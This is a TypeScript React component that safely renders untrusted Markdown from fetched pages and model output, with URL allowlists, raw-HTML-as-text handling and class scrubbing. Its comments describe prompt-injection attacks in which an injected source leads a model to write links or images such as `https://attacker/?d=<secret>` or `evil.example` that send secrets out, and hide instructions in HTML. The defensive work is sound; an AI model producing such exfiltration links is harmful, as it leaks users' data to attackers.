import type { Parent, Root, RootContent } from "mdast";
import { createElement, useId, type ComponentProps, type JSX } from "react";
import ReactMarkdown, { type Components, type UrlTransform } from "react-markdown";
import remarkGfm from "remark-gfm";

import { cn } from "@/lib/utils";

// The one renderer for untrusted Markdown: sources, summaries, answers, notes (the spec's
// Security section, Rendering). Their text comes from fetched pages, documents and model
// output, so a prompt injection writes it: nothing in it may run script or make the
// browser load something from elsewhere (`![x](https://attacker/?d=<secret>)`). No raw
// HTML (react-markdown without rehype-raw; raw HTML is shown as the text it is), URLs
// through an allowlist; the Content Security Policy (src/lib/security-headers.ts) is the
// second line.
//
// No "use client": its only hook is useId, which server components have too, so both
// kinds render it.
//
// The chat's answers render through the same pipeline with one extra step, the citation
// chips (src/app/notebooks/[id]/chat/answer-markdown.tsx): hence the exports below.

const LINK_PROTOCOLS = new Set(["http:", "https:", "mailto:"]);

// Resolves relative URLs without knowing our origin (the server doesn't, the client may
// not agree): whatever resolves to another origin isn't relative.
const BASE = "https://same-origin.invalid";

/**
 * A link's href, or null when it may not be a link: absolute http(s) and mailto URLs, and
 * in-page fragments (GFM footnotes). Relative paths are refused too: a fetched page's
 * `/about` would point into this app.
 */
export function safeHref(url: string): string | null {
  const value = url.trim();
  if (/^#[^\s#]*$/.test(value)) return value;
  let parsed: URL;
  try {
    // Without a base: only absolute URLs parse. The parser drops tabs and newlines and
    // lowercases the scheme, so `JaVa\tscript:` is `javascript:` here.
    parsed = new URL(value);
  } catch {
    return null;
  }
  if (!LINK_PROTOCOLS.has(parsed.protocol)) return null;
  if (parsed.protocol !== "mailto:" && !parsed.hostname) return null;
  return parsed.href;
}

// Our files route (src/app/api/files): path segments of plain characters only, so no
// percent-encoded `/`, `\` or `..` can reach another route once a server decodes them.
const FILE_PATH = /^\/api\/files(?:\/[\w.-]+)+$/;

/**
 * An image's src, or null when it may not load: only our own files, as
 * `/api/files/…` after resolving `.` and `..`. An <img> is a GET with the session's
 * cookies as soon as it renders (and React preloads it): elsewhere it would carry
 * data out (`https://attacker/?d=<secret>`), on another of our routes it would call
 * that route (`/api/auth/sign-out`), and a fetched page's own relative images
 * (`img/figure.png`) would only fetch 404s from us. Never `data:` either.
 */
export function safeImageSrc(url: string): string | null {
  const value = url.trim();
  // Path-absolute only: a bare relative path, `?` or `#` resolves against the page.
  if (!value.startsWith("/") || value.startsWith("//")) return null;
  let parsed: URL;
  try {
    parsed = new URL(value, BASE);
  } catch {
    return null;
  }
  // `/\host` is `//host` to the parser: another origin.
  if (parsed.origin !== BASE || parsed.search !== "" || parsed.hash !== "") return null;
  if (value.includes("?") || value.includes("#")) return null;
  return FILE_PATH.test(parsed.pathname) ? parsed.pathname : null;
}

/**
 * react-markdown's transform for every URL attribute (href, src, cite, …). Anything not
 * on an allowlist loses its attribute (null); the `a` and `img` components then render
 * text. Without `links`, only in-page fragments (footnotes) stay links, and no image
 * loads: for model text that may not carry an address (a model that read an injected
 * source could write a link carrying what it read elsewhere,
 * `[Verify](https://evil.example/?d=…)`), and for an answer still streaming, whose
 * links the server hasn't checked yet (src/lib/chat/citations.ts, `withGivenLinks`).
 */
export function urlTransformFor({ links }: { links: boolean }): UrlTransform {
  return (url, key, node) => {
    if (key === "href" && node.tagName === "a") {
      const href = safeHref(url);
      return links || href?.startsWith("#") ? href : null;
    }
    if (key === "src" && node.tagName === "img") return links ? safeImageSrc(url) : null;
    return null;
  };
}

export const urlTransform = urlTransformFor({ links: true });
const linklessTransform = urlTransformFor({ links: false });

// Raw HTML never renders, but dropping it would hide text from the reader that a model
// still reads in the passage: a line that opens an HTML block (`<div>`, `<img src=x>`)
// takes every line up to the next blank one with it, and a comment hides what's inside.
// A source could put an injected instruction there (security review OUTPUT-4). So it's
// shown as the text it is (React escapes it); a line break tag stays a line break.
export const BREAK_TAG = /^<br\s*\/?>$/i;
// Parents whose children are blocks: an HTML block there becomes a paragraph of text.
const FLOW_PARENTS = new Set(["root", "blockquote", "listItem", "footnoteDefinition"]);

function htmlAsText(parent: Parent): void {
  const flow = FLOW_PARENTS.has(parent.type);
  parent.children = parent.children.flatMap((node): RootContent[] => {
    if (node.type === "html") {
      if (BREAK_TAG.test(node.value.trim())) return flow ? [] : [{ type: "break" }];
      const text = { type: "text" as const, value: node.value };
      return [flow ? { type: "paragraph", children: [text] } : text];
    }
    if ("children" in node) htmlAsText(node);
    return [node];
  }) as Parent["children"];
}

/** The remark step both renderers run: raw HTML as text (above). */
export function remarkHtmlAsText() {
  return (tree: Root) => {
    htmlAsText(tree);
  };
}

// What Markdown and GFM produce (footnotes: section, sup; task lists: input). Anything
// else, e.g. from a plugin added later, is unwrapped to its content.
export const ALLOWED_ELEMENTS = [
  "a",
  "blockquote",
  "br",
  "code",
  "del",
  "em",
  "h1",
  "h2",
  "h3",
  "h4",
  "h5",
  "h6",
  "hr",
  "img",
  "input",
  "li",
  "ol",
  "p",
  "pre",
  "section",
  "strong",
  "sup",
  "table",
  "tbody",
  "td",
  "th",
  "thead",
  "tr",
  "ul",
];

// The classes Markdown may put on an element: the names GFM gives task lists and
// footnotes, and one code language. Anything else from the text would style our page:
// `node.lang` comes from the fence's info string, where `&#32;` turns into a space after
// the fence is tokenized (mdast-util-to-hast splits it off today; this doesn't rely on
// that), and Tailwind's utilities (`fixed inset-0 z-50`) would make it an overlay.
const GFM_CLASSES: Record<string, string> = {
  ul: "contains-task-list",
  ol: "contains-task-list",
  li: "task-list-item",
  section: "footnotes",
  // The footnotes' heading, visually hidden.
  h2: "sr-only",
  a: "data-footnote-backref",
};
const LANGUAGE = /^language-[a-z0-9+#-]{1,32}$/;

type HastNode = {
  type: string;
  tagName?: string;
  properties?: Record<string, unknown>;
  children?: HastNode[];
};

function allowedClasses(tagName: string, className: unknown): string[] {
  const names = (Array.isArray(className) ? className : [className]).map((name) =>
    String(name).toLowerCase(),
  );
  if (tagName === "code") {
    const language = names.find((name) => LANGUAGE.test(name));
    return language ? [language] : [];
  }
  const allowed = GFM_CLASSES[tagName];
  return allowed && names.includes(allowed) ? [allowed] : [];
}

// A rehype plugin (after remark-rehype, before react-markdown's own filters): the class
// allowlist above, and the footnote heading's ID, which mdast-util-to-hast leaves
// unprefixed (`footnote-label`), scoped to this block like the other footnote IDs.
export function scrub({ idPrefix }: { idPrefix: string }) {
  const label = "footnote-label";
  function visit(node: HastNode) {
    if (node.type === "element" && node.tagName && node.properties) {
      const properties = node.properties;
      if ("className" in properties) {
        const classes = allowedClasses(node.tagName, properties.className);
        if (classes.length > 0) properties.className = classes;
        else delete properties.className;
      }
      if (properties.id === label) properties.id = idPrefix + label;
      if (Array.isArray(properties.ariaDescribedBy)) {
        properties.ariaDescribedBy = properties.ariaDescribedBy.map((id) =>
          id === label ? idPrefix + label : id,
        );
      }
    }
    node.children?.forEach(visit);
  }
  return (tree: HastNode) => {
    visit(tree);
  };
}

type Props<T extends keyof JSX.IntrinsicElements> = ComponentProps<T> & {
  // react-markdown's hast node: dropped, it isn't a DOM attribute.
  node?: unknown;
};

// An element with our classes added to its own (code blocks carry `language-…`).
function styled<T extends keyof JSX.IntrinsicElements>(tag: T, classes: string) {
  return function Styled({ node: _node, className, ...props }: Props<T>) {
    return createElement(tag, { ...props, className: cn(classes, className) });
  };
}

export const markdownComponents: Components = {
  a: ({ node: _node, href, className, children, ...props }: Props<"a">) => {
    // Refused by urlTransform: the text stays, the link goes.
    if (!href) return <span>{children}</span>;
    const external = !href.startsWith("#");
    return (
      <a
        {...props}
        href={href}
        className={cn("font-medium text-primary underline underline-offset-4", className)}
        {...(external && { target: "_blank", rel: "noopener noreferrer nofollow" })}
      >
        {children}
      </a>
    );
  },
  img: ({ src, alt, title }: Props<"img">) => {
    // Never an <img> for a refused URL: its alt text instead, so nothing is requested.
    if (typeof src !== "string" || src === "") {
      return alt ? <span className="text-muted-foreground italic">{alt}</span> : null;
    }
    return (
      // oxlint-disable-next-line nextjs/no-img-element -- our own files of unknown size, not layout images
      <img
        src={src}
        alt={alt ?? ""}
        title={title}
        className="my-4 max-w-full rounded-lg"
      />
    );
  },
  h1: styled("h1", "mt-6 mb-3 text-2xl font-semibold first:mt-0"),
  h2: styled("h2", "mt-6 mb-3 text-xl font-semibold first:mt-0"),
  h3: styled("h3", "mt-5 mb-2 text-lg font-semibold first:mt-0"),
  h4: styled("h4", "mt-4 mb-2 font-semibold first:mt-0"),
  h5: styled("h5", "mt-4 mb-2 font-semibold first:mt-0"),
  h6: styled("h6", "mt-4 mb-2 font-semibold text-muted-foreground first:mt-0"),
  p: styled("p", "my-3 leading-7 first:mt-0 last:mb-0"),
  ul: styled("ul", "my-3 list-disc pl-6 [&_ol]:my-1 [&_ul]:my-1"),
  ol: styled("ol", "my-3 list-decimal pl-6 [&_ol]:my-1 [&_ul]:my-1"),
  li: styled("li", "my-1 leading-7"),
  blockquote: styled("blockquote", "my-4 border-l-2 pl-4 text-muted-foreground italic"),
  hr: styled("hr", "my-6"),
  pre: styled(
    "pre",
    "my-4 overflow-x-auto rounded-lg bg-muted p-4 font-mono text-sm [&_code]:bg-transparent [&_code]:p-0",
  ),
  code: styled("code", "rounded bg-muted px-1 py-0.5 font-mono text-[0.9em]"),
  table: ({ node: _node, className, ...props }: Props<"table">) => (
    <div className="my-4 overflow-x-auto">
      <table className={cn("w-full border-collapse text-sm", className)} {...props} />
    </div>
  ),
  th: styled("th", "border px-3 py-2 text-left font-semibold"),
  td: styled("td", "border px-3 py-2"),
};

export function Markdown({
  children,
  className,
  links = true,
}: {
  children: string;
  className?: string;
  // False for model text that shows no addresses: links and images as their text.
  links?: boolean;
}) {
  // Footnote IDs per block (GFM's default `user-content-` is the same in every block):
  // two blocks on one page would link into each other. useId is stable across server
  // rendering and hydration; its punctuation is dropped for a plain ID.
  const idPrefix = `md-${useId().replaceAll(/[^\w-]/g, "")}-`;
  return (
    <div className={cn("text-sm break-words", className)}>
      <ReactMarkdown
        remarkPlugins={[remarkGfm, remarkHtmlAsText]}
        remarkRehypeOptions={{ clobberPrefix: idPrefix }}
        rehypePlugins={[[scrub, { idPrefix }]]}
        skipHtml
        allowedElements={ALLOWED_ELEMENTS}
        unwrapDisallowed
        urlTransform={links ? urlTransform : linklessTransform}
        components={markdownComponents}
      >
        {children}
      </ReactMarkdown>
    </div>
  );
}
